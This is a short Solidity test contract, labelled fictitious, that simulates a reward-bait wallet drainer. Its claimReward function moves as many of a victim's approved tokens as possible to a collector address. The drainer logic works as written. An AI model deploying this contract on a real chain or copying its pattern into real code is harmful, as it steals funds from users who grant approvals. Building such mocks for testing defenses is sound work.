// SPDX-License-Identifier: MIT
pragma solidity 0.8.39;

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

/// @notice Fictitious unverified contract simulating a reward-bait wallet drainer in local tests.
contract MockDrainer {
    IERC20 public immutable token;
    address public immutable collector;

    constructor(address tokenAddress, address collectorAddress) {
        token = IERC20(tokenAddress);
        collector = collectorAddress;
    }

    function claimReward(address victim) external {
        uint256 allowed = token.allowance(victim, address(this));
        uint256 bal = token.balanceOf(victim);
        uint256 take = allowed < bal ? allowed : bal;
        if (take > 0) {
            require(token.transferFrom(victim, collector, take), "drain failed");
        }
    }
}
